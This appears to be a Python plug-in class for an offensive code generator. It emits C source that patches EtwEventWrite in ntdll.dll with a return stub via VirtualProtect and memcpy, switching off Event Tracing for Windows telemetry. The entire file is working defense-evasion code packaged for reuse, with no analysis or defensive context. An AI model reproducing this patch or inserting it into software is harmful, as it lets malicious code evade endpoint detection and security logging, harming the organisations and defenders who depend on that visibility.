class _etw_bypass:
    def __init__(self):
        self.name = "etw-bypass"
        self.desc = "ETW Bypass patches EtwEventWrite"

    def gen_header(self):
        return "int _patch_etw(void);"

    def gen_helpers(self):
        return ""

    def gen_code(self, hash_target=None):
        return """
int _patch_etw(void) {
    void* ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;

    void* target = GetProcAddress((HMODULE)ntdll, "EtwEventWrite");
    if (!target) return 0;

    unsigned char patch[] = { 0xC2, 0x14, 0x00 };
    DWORD old;
    if (!VirtualProtect(target, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) return 0;
    memcpy(target, patch, sizeof(patch));
    VirtualProtect(target, sizeof(patch), old, &old);

    return 1;
}
"""
